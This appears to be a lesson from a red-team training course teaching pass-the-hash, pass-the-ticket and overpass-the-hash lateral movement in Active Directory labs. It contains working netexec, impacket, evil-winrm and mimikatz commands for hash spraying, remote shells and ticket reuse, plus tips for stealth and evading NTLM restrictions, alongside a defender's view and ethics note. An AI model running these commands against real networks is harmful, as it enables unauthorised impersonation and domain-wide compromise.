---
title: Credential Access — Pass-the-Hash and Pass-the-Ticket
status: draft
level: intermediate
time: 90 min
created: 2026-12-20
prerequisites: [07-active-directory/02-ad-enumeration, 06-windows-privesc/04-stored-creds-and-misc]
tools: [netexec, impacket, mimikatz, evil-winrm]
lab-safe: yes
---

# Lesson 07.04 — Credential Access: Pass-the-Hash and Pass-the-Ticket

> After this lesson you can move laterally across a domain by reusing NT hashes (Pass-the-Hash) and Kerberos tickets (Pass-the-Ticket / overpass-the-hash) without ever cracking a password.

## 1. Concept

In AD, the **NT hash is the password** for NTLM authentication — you don't need the plaintext. **Pass-the-Hash (PtH)** authenticates with the hash directly. **Pass-the-Ticket (PtT)** reuses a stolen Kerberos ticket (TGT/TGS). **Overpass-the-Hash** turns an NT hash into a Kerberos TGT. Combine with lateral-movement tools and you spread across the domain.

Analogy: the hash is a photocopy of someone's badge that still opens doors; you don't need to know how they made it, just swipe it.

New terms (→ `GLOSSARY.md`): **Pass-the-Hash**, **Pass-the-Ticket**, **overpass-the-hash**, **lateral movement**, **ccache/kirbi**.

## 2. Why it matters

- **Defender's view:** PtH is why local-admin password reuse is catastrophic (one hash opens every box) — mitigated by LAPS, unique local admin passwords, and tiering. Watch NTLM logons from unusual hosts.
- **Attacker's view:** the engine of lateral movement — a single dumped hash (Lesson 06.04) can own dozens of machines.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `nxc smb SUBNET -u admin -H <NThash>` | Spray a hash; find where it's local admin (`(Pwn3d!)`) |
| `impacket-psexec corp/admin@HOST -hashes :<NThash>` | SYSTEM shell via PtH |
| `impacket-wmiexec corp/admin@HOST -hashes :<NThash>` | Quieter PtH exec |
| `evil-winrm -i HOST -u admin -H <NThash>` | WinRM shell via PtH |
| `impacket-getTGT corp/u -hashes :<NThash>` | Overpass-the-hash → TGT (.ccache) |
| `export KRB5CCNAME=u.ccache; impacket-psexec -k -no-pass corp/u@HOST` | Pass-the-Ticket |
| `mimikatz "sekurlsa::pth /user:.. /ntlm:.. /run:cmd"` | PtH from Windows |

## 4. Demonstration

**Find where a hash is local admin (hash spraying):**

```bash
nxc smb 192.168.56.0/24 -u administrator -H 8846f7eaee8fb117ad06bdd830b7586c
```

```text
SMB  192.168.56.11  WS01   [+] CORP\administrator 8846f7...  (Pwn3d!)
SMB  192.168.56.12  WS02   [+] CORP\administrator 8846f7...  (Pwn3d!)
```

`(Pwn3d!)` = you have admin there. Get a shell:

```bash
impacket-wmiexec corp.local/administrator@192.168.56.11 -hashes :8846f7eaee8fb117ad06bdd830b7586c
# C:\> whoami → corp\administrator
```

**Overpass-the-hash → Pass-the-Ticket** (use Kerberos instead of NTLM, e.g. to beat NTLM restrictions):

```bash
impacket-getTGT corp.local/svc_sql -hashes :<NThash>     # writes svc_sql.ccache
export KRB5CCNAME=svc_sql.ccache
impacket-psexec -k -no-pass corp.local/svc_sql@sql01.corp.local
```

What to notice: for NTLM PtH the format is `-hashes :<NT>` (empty LM before the colon). `wmiexec` is quieter than `psexec`. Prefer Kerberos (PtT) when NTLM is blocked or for stealth. Every newly accessed host → dump its hashes (06.04) → spray again. That loop is lateral movement.

## 5. Hands-on practice

Target: *your own AD lab with at least two member hosts.*

1. From the admin hash you dumped (06.04), spray the subnet with `nxc smb -H`.
2. Identify a `(Pwn3d!)` host and get a shell with `wmiexec`/`evil-winrm`.
3. On that host, dump hashes and spray again — observe lateral spread.
4. Do an overpass-the-hash: `getTGT` then `psexec -k -no-pass`.
5. Note which hosts fall to NTLM vs require Kerberos.

## 6. Verification

- [ ] I authenticated to a host using only an NT hash.
- [ ] I identified `(Pwn3d!)` hosts via hash spraying.
- [ ] I performed overpass-the-hash → Pass-the-Ticket.
- [ ] I chained one host's hashes to access another.

## 7. Check yourself

1. Why don't you need the plaintext password to log in with NTLM?
2. What does `(Pwn3d!)` from NetExec tell you?
3. What is overpass-the-hash and when is it useful?
4. Why is local-admin password reuse so dangerous?

(Answers at the bottom.)

## 8. Ethics and safety note

PtH/PtT is full impersonation across machines — extremely high impact and heavily monitored in production. Lab/authorized domains only. Never move laterally outside your authorized scope. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the spray results, exec method, and lateral path to `12-labs/<ad-lab>/` (redact hashes). Commit:

```bash
git add -A && git commit -m "redteam: add ad 07.04 (pth and ptt)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| PtH denied everywhere | Not local admin / LAPS | Spray to find a Pwn3d host; target the right account |
| `wmiexec` hangs | Firewall / WMI blocked | Try `psexec`, `smbexec`, or WinRM (`evil-winrm`) |
| Kerberos `-k` fails | Clock skew / use FQDN | Sync time; use host FQDN, set `KRB5CCNAME` |
| NTLM blocked | Restricted NTLM | Switch to Kerberos PtT (overpass-the-hash) |

## Further reading

- Impacket examples; NetExec wiki; HackTricks "Pass the Hash"/"Pass the Ticket"; mimikatz sekurlsa.

## Answers

1. NTLM proves knowledge of the hash, not the plaintext; presenting the hash satisfies the protocol.
2. You have local administrator rights on that host with the supplied credential/hash.
3. Converting an NT hash into a Kerberos TGT, so you can authenticate via Kerberos (useful when NTLM is blocked or for stealth).
4. One shared local-admin hash passes to every machine that reuses it, so a single compromise spreads domain-wide.
